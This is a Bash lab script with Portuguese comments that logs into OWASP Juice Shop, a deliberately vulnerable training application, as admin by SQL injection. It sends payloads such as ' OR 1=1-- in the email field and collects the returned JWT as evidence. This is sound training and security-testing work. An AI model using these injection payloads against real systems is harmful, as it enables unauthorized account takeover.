#!/usr/bin/env bash
# JS-01: SQL injection no login do Juice Shop (OWASP A03).
# A API de login monta a query com a entrada do email. O payload ' OR 1=1--
# loga como o primeiro usuario da tabela (admin@juice-sh.op), sem senha.
# Desafio "Login Admin" (2 estrelas).
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"
exige_alvo "$JUICE" "Juice Shop"
inicia_evidencia "juice_01_sqli_login.txt"

log "# 1) login normal com credencial inventada: deve falhar (401)"
req "login invalido" \
    -X POST "$JUICE/rest/user/login" \
    -H "Content-Type: application/json" \
    -d '{"email":"naoexiste@x.op","password":"x"}'

log ""
log "# 2) SQLi: email = ' OR 1=1--  loga como o 1o usuario (admin)"
req "SQLi login admin" \
    -X POST "$JUICE/rest/user/login" \
    -H "Content-Type: application/json" \
    -d '{"email":"'\'' OR 1=1--","password":"x"}'

log ""
log "# 3) variante mirando o email do admin direto"
req "SQLi mirando admin@juice-sh.op" \
    -X POST "$JUICE/rest/user/login" \
    -H "Content-Type: application/json" \
    -d '{"email":"admin@juice-sh.op'\''--","password":"x"}'

echo
echo ">>> Esperado: passo 2 retorna 200 com um token JWT (campo authentication.token)."
echo "    Decodifique o JWT (jwt.io ou base64) e mostre email=admin no relatorio."
echo "    Evidencia em $ARQ_EVID"
